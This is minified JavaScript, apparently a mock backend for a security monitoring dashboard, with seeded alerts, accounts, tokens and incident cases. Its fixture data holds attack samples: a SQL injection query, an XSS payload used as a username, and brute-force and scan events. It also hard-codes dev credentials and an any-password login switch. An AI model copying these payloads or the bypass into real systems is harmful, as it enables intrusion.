/add`)],status:`acknowledged`}),u({ruleRef:`proc_creation_win_conhost_legacy_option`,events:[h(38,`C:\\Windows\\System32\\conhost.exe`,`conhost.exe 0xffffffff -ForceV1`,re,`High`)]}),u({ruleRef:`centinela-ssh-bruteforce`,events:Array.from({length:11},(e,t)=>s.sshFailure(c(2880)+t*8e3,`bastion-01`,`root`,`192.0.2.200`)),status:`closed`,resolution:`true_positive`,groupKey:`source.ip=192.0.2.200,host.name=bastion-01`});let ae=Array.from({length:5},(e,t)=>s.web({ts:c(4320)+t*3e3,host:`web-02`,ip:`10.20.9.5`,path:`/`,status:404,ua:`Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.example/book/nse.html)`}));u({ruleRef:`web_susp_useragents`,events:ae,status:`closed`,resolution:`false_positive`,note:`Quarterly internal vulnerability scan.`,count:5}),u({ruleRef:`centinela-web-scanning-burst`,events:ae,status:`closed`,resolution:`false_positive`,groupKey:`source.ip=10.20.9.5,host.name=web-02`}),u({ruleRef:`centinela-sudo-user-not-in-sudoers`,events:[s.auth({ts:c(5760),host:`db-01`,program:`sudo`,text:`intern : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/intern ; USER=root ; COMMAND=/usr/bin/apt install htop`,action:`sudo_not_in_sudoers`,outcome:`failure`,category:`iam`,user:`intern`})],status:`closed`,resolution:`benign`}),u({ruleRef:`web_sql_injection_in_access_logs`,events:[s.web({ts:c(7200),host:`web-02`,ip:`198.51.100.140`,path:`/products`,query:`id=1%20UNION%20SELECT%20version()`,status:500,ua:`sqlmap/1.7`})],status:`closed`,resolution:`true_positive`});for(let[e,t]of[[320,!1],[319,!1],[318,!0]])s.windowsLogon({ts:c(e),host:`WS-0187`,user:`soporte`,ip:`10.20.10.31`,success:t});s.syslogMessage({ts:c(240),host:`db-01`,pid:21450,command:`/usr/local/bin/backup.sh`,peer:`10.20.0.40`});for(let e of[150,149])s.fortigateVpnLoginFail({ts:c(e),host:`fw-01`,user:`soporte`,ip:`203.0.113.77`,peer:`10.20.0.1`});s.journaldSsh({ts:c(120),host:`app-01`,user:`mquispe`,ip:`10.20.0.10`,pid:4120}),s.sysmonLinuxProcess({ts:c(119),host:`app-01`,user:`inventario`,pid:4188,image:`/usr/bin/gzip`,commandLine:`gzip -9 /var/lib/inventario/export/stock.csv`,parentImage:`/usr/bin/bash`,parentCommandLine:`/bin/bash /opt/inventario/bin/export-stock`}),s.m365SigninFailure({ts:c(130),connector:`m365-andes`,user:`ana@example.org`,ip:`203.0.113.88`});let oe=c(Jn),se=oe+24*Kn+Gn;l.push({alert:{id:zn(se,r),ruleId:`centinela-host-silent`,ruleTitle:`A host stopped sending events`,ruleType:`system`,level:`medium`,status:`new`,resolution:null,note:null,dedupKey:`centinela-host-silent|${qn}`,groupKey:qn,host:qn,techniques:[`T1685`],tactics:[`defense-impairment`],entities:{ips:[],users:[],hosts:[qn]},firstSeen:new Date(oe).toISOString(),lastSeen:new Date(se).toISOString(),count:1,author:`Ámbar`,ruleUrl:null,license:`AGPL-3.0-only`,createdAt:new Date(se).toISOString(),updatedAt:new Date(se).toISOString()},eventIds:[]});let ce=[...s.events].sort(mr),le=l.sort((e,t)=>hr(e.alert,t.alert));return{attack:i,events:ce,alerts:le.map(e=>e.alert),alertEvents:new Map(le.map(e=>[e.alert.id,e.eventIds])),rules:a.sort(gr),ruleSources:o}}function mr(e,t){return t.ts.localeCompare(e.ts)||t.id.localeCompare(e.id)}function hr(e,t){return t.lastSeen.localeCompare(e.lastSeen)||t.id.localeCompare(e.id)}function gr(e,t){return Ze[t.level]-Ze[e.level]||e.title.localeCompare(t.title)||e.id.localeCompare(t.id)}function T(e,t,n,r){let i={type:`about:blank`,title:t,status:e,...n?{detail:n}:{},...r?{errors:r}:{}};return v.json(i,{status:e,headers:{"Content-Type":`application/problem+json`}})}function E(e){return T(400,`Bad Request`,`The request is invalid.`,e.issues.map(e=>({path:e.path.join(`.`),message:e.message})))}function D(e){let t=new URL(e.url).searchParams,n={};for(let e of new Set(t.keys())){let r=t.getAll(e);n[e]=r.length>1?r:r[0]??``}return n}async function O(e){try{return await e.json()}catch{return}}var k=`admin`,_r=`centinela-dev`,vr=`000000`,yr={admin:k,analyst:`ana.torres`,viewer:`luis.vega`},br=`mock-csrf-token`,xr=6e4,A=1440*xr,Sr=10,Cr={analyst:`PATCH /api/alerts/:id.POST /api/alerts/bulk.POST /api/cases.PATCH /api/cases/:id.POST /api/cases/:id/alerts.POST /api/cases/:id/alerts/remove.POST /api/cases/:id/comments.POST /api/cases/:id/close.POST /api/cases/:id/reopen.POST /api/searches.DELETE /api/searches/:id.GET /api/events/export.POST /api/ingest/upload.POST /api/archive/restore.POST /api/archive/release.GET /api/rules/new.POST /api/rules/check.POST /api/rules/try.POST /api/rules.PATCH /api/rules/:id.PUT /api/rules/:id.DELETE /api/rules/:id.POST /api/rules/:id/hunt.POST /api/rules/:id/hunt/stop.POST /api/exceptions.POST /api/exceptions/reach.PATCH /api/exceptions/:id.POST /api/exceptions/:id/end.PATCH /api/entities/:kind/:name.GET /api/inventory.POST /api/inventory.POST /api/indicators/lists.PATCH /api/indicators/lists/:id.DELETE /api/indicators/lists/:id.POST /api/indicators/lists/:id/file`.split(`.`),admin:[`GET /api/accounts`,`POST /api/accounts`,`PATCH /api/accounts/:id`,`POST /api/accounts/:id/password`,`POST /api/accounts/:id/second-factor/off`,`GET /api/tokens`,`POST /api/tokens`,`POST /api/tokens/:id/revoke`,`GET /api/audit`,`POST /api/hosts`,`PATCH /api/hosts/:name`,`POST /api/connectors`,`PATCH /api/connectors/:id`,`DELETE /api/connectors/:id`,`POST /api/connectors/:id/test`]},wr=e=>`01930f6e-8a4b-7c2d-9e1f-acc0${e.toString(16).padStart(8,`0`)}`;function Tr(e){return Array.from({length:4},(t,n)=>((e*7919+n*104729+4e4)%1048576).toString(32).padStart(4,`x`).slice(-4)).join(`-`)}function Er(e,t){return{account:{id:wr(e),name:``,role:`analyst`,origin:`dashboard`,secondFactor:!1,temporaryUntil:null,createdAt:new Date(Date.now()-30*A).toISOString(),createdBy:k,lastSignInAt:null,disabledAt:null,...t},password:_r,codes:t.secondFactor?[Tr(1),Tr(2),Tr(3)]:[]}}function Dr(){let e=e=>new Date(Date.now()-e).toISOString();return{signedIn:wr(1),secondFactorFor:[],anyPassword:!1,made:10,people:[Er(1,{username:k,role:`admin`,origin:`configuration`,createdBy:null,createdAt:e(40*A),lastSignInAt:e(5*xr)}),Er(2,{username:yr.analyst,name:`Ana Torres`,secondFactor:!0,lastSignInAt:e(130*xr)}),Er(3,{username:yr.viewer,name:`Luis Vega`,role:`viewer`,lastSignInAt:e(3*A)}),Er(4,{username:`marta.rios`,name:`Marta Ríos`,createdAt:e(2*A),temporaryUntil:new Date(Date.now()+5*A).toISOString()}),Er(5,{username:`night.shift`,name:fr(`Contractor`,w.script),disabledAt:e(9*A),lastSignInAt:e(12*A)})]}}var j=Dr();function Or(){j.anyPassword=!0}var kr=(e,t)=>e.toLowerCase()===t.toLowerCase(),Ar=e=>j.people.find(({account:t})=>kr(t.username,e)),jr=()=>j.people.find(({account:e})=>e.id===j.signedIn);function Mr({account:e,codes:t}){let n=j.secondFactorFor.includes(e.role);return{id:e.id,username:e.username,name:e.name,role:e.role,origin:e.origin,secondFactor:e.secondFactor,secondFactorRequired:n,recoveryCodes:t.length,pending:e.temporaryUntil===null?n&&!e.secondFactor?`second-factor`:null:`password`,expiresAt:new Date(Date.now()+720*xr).toISOString()}}function Nr(){let e=jr();return e===void 0?null:Mr(e)}var Pr=(e=!1)=>j.people.map(({account:e})=>e).filter(t=>e||t.disabledAt===null&&t.role!==`viewer`).map(({id:e,username:t,name:n})=>({id:e,username:t,name:n})),M=()=>jr()!==void 0,N=()=>jr()?.account.username??`admin`,Fr=()=>T(401,`Unauthorized`,`Sign in to continue`),P=(e,t,n)=>T(e,`Refused`,n,[{path:t,message:n}]),F=e=>T(409,`Conflict`,`The account cannot be changed so`,[{path:e,message:e}]),Ir=_.all(`/api/*`,({request:e})=>{let t=jr();if(t===void 0)return;let n=new URL(e.url),{pending:r}=Mr(t);if(r!==null&&!n.pathname.startsWith(`/api/auth/`))return P(403,r,`the account cannot do anything else yet`);for(let r of[`analyst`,`admin`])if(!h(t.account.role,r))for(let t of Cr[r]){let[i,a=``]=t.split(` `);if(i===e.method&&ct(n,a).matches)return P(403,`role`,`needs ${r}`)}});function Lr(e,{account:t},n){let r=e=>P(400,e,`Choose another password`);return e.length<12?r(`too-short`):e===n?r(`same`):e.toLowerCase().includes(t.username.toLowerCase())?r(`has-username`):new Set(e).size<5?r(`repeated`):void 0}function Rr(e){async function t(e,t,n){let r=jr();if(r===void 0)return Fr();let i=t.safeParse(await O(e));return i.success?n(r,i.data):E(i.error)}let r=(e,t)=>j.anyPassword||t===e.password,a=()=>P(403,`password-wrong`,`That is not your password`),o=(t,n)=>e({actor:N(),action:t,target:n?.id??null,details:n?{username:n.username}:{}}),c=(e,t)=>{let n=t.replace(/[\s-]/g,``);if(/^\d{6}$/.test(n))return n!==vr;let r=e.codes.filter(e=>e!==t.trim().toLowerCase()),i=r.length<e.codes.length;return e.codes=r,i},l=e=>(j.made+=Sr,e.codes=Array.from({length:Sr},(e,t)=>Tr(j.made+t)),{codes:e.codes}),u=(e,t)=>{if(!M())return Fr();let n=j.people.find(({account:t})=>t.id===e.id);return n===void 0?T(404,`Not Found`,`Account not found`):t(n)},d=e=>(j.made+=1,e.password=Tr(j.made*31),e.account.temporaryUntil=new Date(Date.now()+7*A).toISOString(),e.password);return[_.get(`/api/auth/me`,()=>{let e=jr();return e===void 0?Fr():v.json(Mr(e))}),_.post(`/api/auth/login`,async({request:t})=>{let n=ae.safeParse(await O(t));if(!n.success)return E(n.error);let{username:i,password:a,code:s}=n.data,l=t=>e({actor:i,action:`auth.login_failed`,target:null,details:t===void 0?{}:{reason:t}}),u=Ar(i)??(j.anyPassword?Ar(`admin`):void 0);if(!u||u.account.disabledAt!==null||!r(u,a))return l(),T(401,`Unauthorized`,`Wrong user name or password`);let{account:d}=u;if(d.temporaryUntil!==null&&Date.parse(d.temporaryUntil)<Date.now())return l(`temporary-expired`),P(401,`temporary-expired`,`The temporary password has expired`);if(d.secondFactor&&!j.anyPassword){if(s===void 0)return P(401,`code-needed`,`A code is needed`);if(!c(u,s))return l(`code-wrong`),P(401,`code-wrong`,`The code is not right`)}return j.signedIn=d.id,d.lastSignInAt=new Date().toISOString(),o(`auth.login`),document.cookie=`${je}=${br}; Path=/; Secure; SameSite=Strict`,v.json(Mr(u))}),_.post(`/api/auth/logout`,()=>M()?(o(`auth.logout`),j.signedIn=null,new v(null,{status:204})):Fr()),_.post(`/api/auth/password`,({request:e})=>t(e,s,(e,{current:t,password:n})=>e.account.origin===`configuration`?F(`configuration`):r(e,t)?Lr(n,e,t)||(e.password=n,e.account.temporaryUntil=null,o(`auth.password`),v.json(Mr(e))):a())),_.post(`/api/auth/second-factor/draft`,({request:e})=>t(e,i,(e,{password:t})=>{if(!r(e,t))return a();let n=`JBSWY3DPEHPK3PXPJBSWY3DPEHPK3PXP`,i=`Ambar:${encodeURIComponent(e.account.username)}`,o=new URLSearchParams({secret:n,issuer:`Ambar`}).toString(),s={secret:n.replace(/(.{4})(?=.)/g,`$1 `),uri:`otpauth://totp/${i}?${o.replaceAll(`+`,`%20`)}`,draft:`draft-of-${e.account.id}`};return v.json(s)})),_.post(`/api/auth/second-factor`,({request:e})=>t(e,ot,(e,{draft:t,code:n})=>{let r=n.replace(/[\s-]/g,``),i=/^\d{6}$/.test(r)&&r!==`000000`;return t!==`draft-of-${e.account.id}`||!i?P(400,`code-wrong`,`The code is not right`):(e.account.secondFactor=!0,o(`auth.second_factor_on`),v.json(l(e)))})),_.post(`/api/auth/second-factor/off`,({request:e})=>t(e,le,(e,{password:t,code:n})=>j.secondFactorFor.includes(e.account.role)?F(`second-factor-required`):r(e,t)?c(e,n)?(e.account.secondFactor=!1,e.codes=[],o(`auth.second_factor_off`),new v(null,{status:204})):P(403,`code-wrong`,`The code is not right`):a())),_.post(`/api/auth/recovery-codes`,({request:e})=>t(e,i,(e,{password:t})=>r(e,t)?(o(`auth.recovery_codes`),v.json(l(e))):a())),_.get(`/api/accounts`,()=>{if(!M())return Fr();let e=j.people.map(({account:e})=>e);return v.json({items:e.toSorted((e,t)=>Number(e.disabledAt!==null)-Number(t.disabledAt!==null)||e.username.localeCompare(t.username,`en`))})}),_.post(`/api/accounts`,async({request:e})=>{if(!M())return Fr();let t=xe.safeParse(await O(e));if(!t.success)return E(t.error);if(Ar(t.data.username))return F(`username-taken`);j.made+=1;let n=Er(j.made,{...t.data,createdAt:new Date().toISOString(),createdBy:N()}),r=d(n);return j.people.push(n),o(`account.create`,n.account),v.json({account:n.account,temporaryPassword:r},{status:201})}),_.patch(`/api/accounts/:id`,async({params:e,request:t})=>{let r=n.safeParse(await O(t));if(!r.success)return E(r.error);let{name:i,role:a,disabled:s}=r.data;return u(e,({account:e})=>{if(a!==void 0||s!==void 0){if(e.id===j.signedIn)return F(`own-account`);if(e.origin===`configuration`)return F(`configuration`)}return i!==void 0&&(e.name=i),a!==void 0&&(e.role=a),s!==void 0&&(e.disabledAt=s?new Date().toISOString():null),o(`account.update`,e),v.json(e)})}),_.post(`/api/accounts/:id/password`,({params:e})=>u(e,e=>{if(e.account.id===j.signedIn)return F(`own-account`);if(e.account.origin===`configuration`)return F(`configuration`);let t=d(e);return o(`account.password`,e.account),v.json({account:e.account,temporaryPassword:t})})),_.post(`/api/accounts/:id/second-factor/off`,({params:e})=>u(e,e=>e.account.id===j.signedIn?F(`own-account`):(e.account.secondFactor=!1,e.codes=[],o(`account.second_factor_off`,e.account),v.json(e.account))))]}function zr(e,t){return e.toString(16).padStart(t,`0`)}function Br(e){return`01930f6e-8a4b-7c2d-9e1f-${zr(e,12)}`}function Vr(){let e=e=>new Date(Date.now()-e*6e4).toISOString();return{nextId:100,tokens:[{id:Br(1),label:`web-01 log shipper`,prefix:`cnt_Q2VudGlu`,sources:[`nginx_access`,`linux_auth`],hosts:[`web-01`],createdAt:e(4320),lastUsedAt:e(2),revokedAt:null},{id:Br(2),label:`old bastion agent`,prefix:`cnt_b2xkYWdl`,sources:[],hosts:[],createdAt:e(43200),lastUsedAt:e(14400),revokedAt:e(10080)}],audit:[{id:Br(10),at:e(5),actor:k,action:`auth.login`,target:null,ip:`192.0.2.10`,details:{}},{id:Br(11),at:e(60),actor:`<script>alert(1)<\/script>`,action:`auth.login_failed`,target:null,ip:`203.0.113.66`,details:{}}]}}var I=Vr(),Hr=()=>T(401,`Unauthorized`,`Sign in to continue`),L=e=>{I.nextId+=1,I.audit.unshift({...e,id:Br(I.nextId),at:new Date().toISOString(),ip:`127.0.0.1`})};function Ur(e){I.nextId+=1;let t=`cnt_mock${zr(I.nextId,39)}`,n={id:Br(I.nextId),label:e.label,prefix:t.slice(0,12),sources:e.sources,hosts:e.hosts,createdAt:new Date().toISOString(),lastUsedAt:null,revokedAt:null};return I.tokens.unshift(n),L({actor:N(),action:`token.create`,target:n.id,details:{label:n.label,sources:n.sources,hosts:n.hosts}}),{token:n,secret:t}}function Wr(){return[...Rr(L),_.get(`/api/tokens`,()=>M()?v.json({items:I.tokens}):Hr()),_.post(`/api/tokens`,async({request:e})=>{if(!M())return Hr();let t=Le.safeParse(await O(e));return t.success?v.json(Ur(t.data),{status:201}):E(t.error)}),_.post(`/api/tokens/:id/revoke`,({params:e})=>{if(!M())return Hr();let t=I.tokens.find(t=>t.id===e.id);return t?(t.revokedAt||(t.revokedAt=new Date().toISOString(),L({actor:N(),action:`token.revoke`,target:t.id,details:{label:t.label}})),v.json(t)):T(404,`Not Found`,`Token not found`)}),_.get(`/api/audit`,({request:e})=>{if(!M())return Hr();let t=new URL(e.url).searchParams.get(`action`),n=t?t.split(`,`):void 0,r=I.audit.filter(e=>!n||n.includes(e.action));return v.json({items:r,nextCursor:null})})]}var Gr=864e5,Kr={from:70,to:41},qr=e=>new Date(Date.now()-e*Gr).toISOString().slice(0,10),R={enabled:!0,problem:null,days:Array.from({length:Kr.from-Kr.to+1},(e,t)=>{let n=41200+t*7919%9e3;return{day:qr(Kr.from-t),events:n,bytes:n*62,storedBytes:n*1100,state:`archived`,until:null,problem:null}})},Jr=({from:e=``,to:t=`9`})=>({day:n})=>n>=e&&n<=t;function Yr(e,t){let n=Jr(e);return R={...R,days:R.days.map(e=>n(e)?t(e):e)},R.days.filter(n).length}var Xr=e=>v.json({...R,days:R.days.filter(Jr(e))});function Zr(){let e=R.days.filter(({state:e})=>e===`waiting`).at(-1)?.day;Yr({},t=>t.day===e?{...t,state:`restored`}:t.state===`restored`&&Date.parse(t.until??``)<=Date.now()?{...t,state:`archived`,until:null}:t)}function Qr(){return[_.get(`/api/archive`,({request:e})=>{let n=t.safeParse(D(e));if(!n.success)return E(n.error);let r=Xr(n.data);return Zr(),r}),_.post(`/api/archive/restore`,async({request:e})=>{let t=a.safeParse(await O(e));if(!t.success)return E(t.error);let{keepDays:n,...r}=t.data;if(!R.enabled)return T(409,`Conflict`,`The server keeps no archive`);let i=new Date(Date.now()+n*Gr).toISOString(),o=Yr(r,e=>({...e,state:e.state===`restored`?`restored`:`waiting`,until:i,problem:null}));return o===0?T(404,`Not Found`,`No day of that range is in the archive`):(L({actor:N(),action:`events.restore`,target:null,details:{...r,days:o,keepDays:n}}),new v(Xr(r).body,{status:202,headers:{"content-type":`application/json`}}))}),_.post(`/api/archive/release`,async({request:e})=>{let t=de.safeParse(await O(e));if(!t.success)return E(t.error);let n=new Date().toISOString(),r=R.days.filter(Jr(t.data)).filter(({state:e})=>e!==`archived`);return Yr(t.data,e=>e.state===`restored`?{...e,until:n}:{...e,state:`archived`,until:null,problem:null}),r.length>0&&L({actor:N(),action:`events.release`,target:null,details:{...t.data,days:r.length}}),Xr(t.data)})]}var $r=new Set([`clamav`,`guacamole`,`vsftpd`]),ei=({logsource:e,supported:t})=>t&&e?.service!==void 0&&$r.has(e.service),ti=e=>({product:`windows`,category:e}),ni=e=>({product:`linux`,service:e}),ri={rules:{enabled:3088,waiting:2540},techniques:{withRules:388,seen:214},feeds:[{feed:`windows_sysmon`,rules:2196,waiting:2196,techniques:151,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:ti(`process_creation`),rules:1368},{logsource:ti(`registry_set`),rules:222}]},{feed:`windows_security`,rules:1537,waiting:1368,techniques:96,arrives:!0,machines:{sending:2,without:0},missing:[{logsource:ti(`process_creation`),rules:1368}]},{feed:`windows_powershell`,rules:169,waiting:169,techniques:1,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:ti(`ps_script`),rules:169}]},{feed:`linux_sysmon`,rules:180,waiting:164,techniques:14,arrives:!1,machines:{sending:0,without:5},missing:[{logsource:{product:`linux`,category:`process_creation`},rules:143}]},{feed:`fortigate`,rules:83,waiting:83,techniques:9,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{category:`proxy`},rules:55}]},{feed:`m365`,rules:9,waiting:9,techniques:0,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{product:`m365`,service:`audit`},rules:9}]},{feed:`windows_channels`,rules:212,waiting:6,techniques:0,arrives:!0,machines:{sending:2,without:0},missing:[`applocker`,`dns-server`,`ldap`,`openssh`].map((e,t)=>({logsource:{product:`windows`,service:e},rules:t<2?2:1}))},{feed:`linux_logs`,rules:36,waiting:3,techniques:0,arrives:!0,machines:{sending:5,without:0},missing:[...$r].map(e=>({logsource:ni(e),rules:1}))},{feed:`web_access`,rules:91,waiting:0,techniques:0,arrives:!0,machines:{sending:1,without:0},missing:[]}],unknown:0},ii=6e4,ai=60*ii,oi=e=>`01930f6e-8a4b-7c2d-9e1f-ca5e${e.toString(16).padStart(8,`0`)}`,si,ci=0;function z(e,t,n=N(),r=new Date){ci+=1,e.entries.push({id:oi(ci),at:r.toISOString(),by:n,action:t}),e.updatedAt=r.toISOString()}function li(e,t,n,r=new Date){ci+=1;let i={id:oi(ci),number:Math.max(0,...e.map(({number:e})=>e))+1,title:t,ownerId:null,openedAt:r.toISOString(),openedBy:n,end:null,updatedAt:r.toISOString(),alertIds:new Set,entries:[]};return e.push(i),i}var ui=e=>({count:e.length,first:e.slice(0,20).map(({id:e,ruleTitle:t})=>({id:e,title:t}))}),di=`203.0.113.77`,fi=`10.20.9.5`;function pi({alerts:e}){let t=[],n=yr.analyst,r=e=>Pr().find(t=>t.username===e)?.id??null,i=t=>e.filter(({status:e,entities:n})=>e!==`new`&&n.ips.includes(t)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen)),a=(e,t)=>new Date(Date.parse(e?.firstSeen??new Date().toISOString())+t*ii),o=i(fi),s=a(o[0],35),c=li(t,`Something is trying every page of web-02`,k,s);c.ownerId=r(k),c.alertIds=new Set(o.map(({id:e})=>e)),z(c,{kind:`opened`,alerts:o.length},k,s);let l={by:k,resolution:`false_positive`,summary:`It is our own scanner, which runs once a month. Next time there will be an exception for its address.`};c.end={...l,at:a(o[0],110).toISOString()};let{by:u,...d}=l;z(c,{kind:`closed`,...d,alerts:0},u,a(o[0],110));let[f,p]=i(di),m=li(t,`Somebody got into bastion-01 as deploy`,k,a(f,20));return m.ownerId=r(n),m.alertIds=new Set([f,p].flatMap(e=>e?.id??[])),z(m,{kind:`opened`,alerts:1},k,a(f,20)),z(m,{kind:`owner`,from:k,to:n},k,a(f,21)),z(m,{kind:`comment`,text:`I called whoever uses deploy: it was not them.
The account is closed, its keys are changed, and the disk of the machine is being copied.`},n,a(f,75)),p&&z(m,{kind:`added`,alerts:ui([p])},n,a(p,4)),z(m,{kind:`comment`,text:`The same address is on web-01 now. I am looking at what it left there.`},n,a(p,9)),t}var B=e=>si??=pi(e),mi=({id:e,number:t,title:n,end:r})=>({id:e,number:t,title:n,state:r===null?`open`:`closed`});function hi(e,t){let n=B(e).find(({alertIds:e})=>e.has(t));return n===void 0?null:mi(n)}var gi=(e,{alertIds:t})=>e.alerts.filter(({id:e})=>t.has(e)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen));function _i(e,t){let n=gi(e,t),r=n.map(({createdAt:e})=>e).toSorted();return{...mi(t),level:n.toSorted((e,t)=>dt(t.level)-dt(e.level))[0]?.level??null,owner:Pr(!0).find(({id:e})=>e===t.ownerId)??null,alerts:n.length,openAlerts:n.filter(({status:e})=>e!==`closed`).length,firstAlertAt:r[0]??null,openedAt:t.openedAt,openedBy:t.openedBy,closedAt:t.end?.at??null,closedBy:t.end?.by??null,resolution:t.end?.resolution??null,summary:t.end?.summary??null,updatedAt:t.updatedAt}}function vi(e,t){let n=({host:e,entities:{hosts:t,users:n,ips:r}})=>[...[e??[],t].flat().map(e=>`host ${e.toLowerCase()}`),...n.filter(e=>!ce(e)).map(e=>`user ${e.toLowerCase()}`),...r.map(e=>`address ${e}`)],r=new Set(n(t)),i=24*ai;return Date.parse(e.firstSeen)<=Date.parse(t.lastSeen)+i&&Date.parse(t.firstSeen)<=Date.parse(e.lastSeen)+i&&n(e).some(e=>r.has(e))}function yi(e,t){let n=new Set(t.map(({id:e})=>e));return e.alerts.filter(({id:t,status:r})=>r!==`closed`&&!n.has(t)&&!hi(e,t)).filter(e=>t.some(t=>vi(e,t))).toSorted((e,t)=>dt(t.level)-dt(e.level)||Date.parse(t.lastSeen)-Date.parse(e.lastSeen)).slice(0,50)}function bi(e,t){let n=gi(e,t);return{case:_i(e,t),alerts:n,entries:t.entries,near:t.end===null?yi(e,n):[]}}var xi=(e,t=e)=>T(409,`Conflict`,`The case cannot be changed so`,[{path:e,message:t}]),Si=()=>T(404,`Not Found`,`Case not found`),V=()=>T(401,`Unauthorized`,`Sign in to continue`);function Ci(e,t,n){let r=B(e).filter(e=>e!==t&&n.some(t=>e.alertIds.has(t)));if(r.length>0)return xi(`in-other-case`,r.map(({number:e})=>e).join(`, `));let i=e.alerts.filter(({id:e})=>n.includes(e)&&!t.alertIds.has(e));if(t.alertIds.size+i.length>500)return xi(`too-many-alerts`);for(let e of i)t.alertIds.add(e.id),e.status===`new`&&(e.status=`acknowledged`);return i}var wi=e=>{let t=e.toSorted((e,t)=>e-t),n=Math.floor(t.length/2);return t.length===0?null:t.length%2==1?t[n]??null:((t[n-1]??0)+(t[n]??0))/2};function Ti(e){async function t(t,n,{schema:r,action:i,needs:a},o){if(!M())return V();let s=g.safeParse(t);if(!s.success)return E(s.error);let c=r.safeParse(await O(n));if(!c.success)return E(c.error);let l=e(),u=B(l).find(({id:e})=>e===s.data.id);if(u===void 0)return Si();if(a!==void 0&&mi(u).state!==a)return xi(a===`open`?`closed`:`not-closed`);let d=u.entries.length,f=o(u,c.data,l);if(f)return f;if(u.entries.length>d){let{number:e}=u;L({actor:N(),action:i,target:u.id,details:{number:e}})}return v.json(bi(l,u))}return[_.get(`/api/cases`,({request:t})=>{if(!M())return V();let n=ue.safeParse(D(t));if(!n.success)return E(n.error);let{state:r,owner:i,q:a,cursor:o,limit:s}=n.data,c=e(),l=i===`me`?Nr()?.id:i===`nobody`?null:i,u=B(c).filter(e=>!r||r.includes(mi(e).state)).filter(e=>l===void 0||e.ownerId===l).filter(({title:e,number:t})=>(a?.toLowerCase().split(/\s+/)??[]).every(n=>e.toLowerCase().includes(n)||n.replace(`#`,``)===`${t}`)).filter(({number:e})=>o===void 0||e<Number(atob(o))).toSorted((e,t)=>t.number-e.number),d=u.slice(0,s),f=d.at(-1);return v.json({items:d.map(e=>_i(c,e)),nextCursor:u.length>s&&f?btoa(`${f.number}`).replace(/=+$/,``):null})}),_.post(`/api/cases`,async({request:t})=>{if(!M())return V();let n=ze.safeParse(await O(t));if(!n.success)return E(n.error);let r=e(),i=B(r),{title:a,alertIds:o,ownerId:s=Nr()?.id??null}=n.data;if(s!==null&&!Pr().some(({id:e})=>e===s))return xi(`owner`);let c=li(i,a,N()),l=Ci(r,c,o);return l instanceof Response?(i.pop(),l):(c.ownerId=s,z(c,{kind:`opened`,alerts:l.length}),L({actor:N(),action:`case.open`,target:c.id,details:{number:c.number,title:a,alerts:l.length}}),v.json(bi(r,c),{status:201}))}),_.get(`/api/cases/people`,()=>M()?v.json({items:Pr()}):V()),_.get(`/api/cases/times`,()=>{if(!M())return V();let t=e(),n=B(t).map(e=>_i(t,e)),r=({openedAt:e,firstAlertAt:t})=>Math.min(Date.parse(e),Date.parse(t??e)),i=(e,t)=>(Date.parse(t)-r(e))/1e3,a=n.filter(({state:e})=>e===`open`),o={days:30,opened:n.length,closed:n.length-a.length,open:a.length,withoutOwner:a.filter(({owner:e})=>e===null).length,toOpen:wi(n.map(e=>i(e,e.openedAt)).filter(e=>e>0)),toClose:wi(n.flatMap(e=>e.closedAt===null?[]:[i(e,e.closedAt)]))};return v.json(o)}),_.get(`/api/cases/near`,({request:t})=>{if(!M())return V();let n=ke.safeParse(D(t));if(!n.success)return E(n.error);let r=e(),i=r.alerts.find(({id:e})=>e===n.data.alert);return i?v.json({alerts:yi(r,[i]),cases:B(r).filter(({end:e})=>e===null).filter(e=>gi(r,e).some(e=>vi(i,e))).toReversed().slice(0,5).map(mi)}):T(404,`Not Found`,`Alert not found`)}),_.get(`/api/cases/:id`,({params:t})=>{if(!M())return V();let n=g.safeParse(t);if(!n.success)return E(n.error);let r=e(),i=B(r).find(({id:e})=>e===n.data.id);return i===void 0?Si():v.json(bi(r,i))}),_.patch(`/api/cases/:id`,({params:e,request:n})=>t(e,n,{schema:rt,action:`case.update`,needs:`open`},(e,{title:t,ownerId:n})=>{let r=e=>Pr(!0).find(t=>t.id===e)?.username??null;if(n&&!Pr().some(({id:e})=>e===n))return xi(`owner`);t!==void 0&&t!==e.title&&(z(e,{kind:`title`,from:e.title,to:t}),e.title=t),n!==void 0&&n!==e.ownerId&&(z(e,{kind:`owner`,from:r(e.ownerId),to:r(n)}),e.ownerId=n)})),_.post(`/api/cases/:id/alerts`,({params:e,request:n})=>t(e,n,{schema:Ce,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=Ci(n,e,t);if(r instanceof Response)return r;r.length>0&&z(e,{kind:`added`,alerts:ui(r)})})),_.post(`/api/cases/:id/alerts/remove`,({params:e,request:n})=>t(e,n,{schema:Ce,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=gi(n,e).filter(({id:e})=>t.includes(e));for(let{id:t}of r)e.alertIds.delete(t);r.length>0&&z(e,{kind:`removed`,alerts:ui(r)})})),_.post(`/api/cases/:id/comments`,({params:e,request:n})=>t(e,n,{schema:We,action:`case.comment`},(e,{text:t})=>{z(e,{kind:`comment`,text:t})})),_.post(`/api/cases/:id/close`,({params:e,request:n})=>t(e,n,{schema:De,action:`case.close`,needs:`open`},(e,{resolution:t,summary:n},r)=>{let i=gi(r,e).filter(({status:e})=>e!==`closed`);for(let e of i)Object.assign(e,{status:`closed`,resolution:t,note:e.note??n});let a=new Date;e.end={at:a.toISOString(),by:N(),resolution:t,summary:n},z(e,{kind:`closed`,resolution:t,summary:n,alerts:i.length},void 0,a)})),_.post(`/api/cases/:id/reopen`,({params:e,request:n})=>t(e,n,{schema:st(),action:`case.reopen`,needs:`closed`},e=>{e.end=null,z(e,{kind:`reopened`})}))]}var Ei=6e4,Di=`00000000-0000-4000-8000-00000000aaaa`;function Oi(e=Date.now()){let t=t=>new 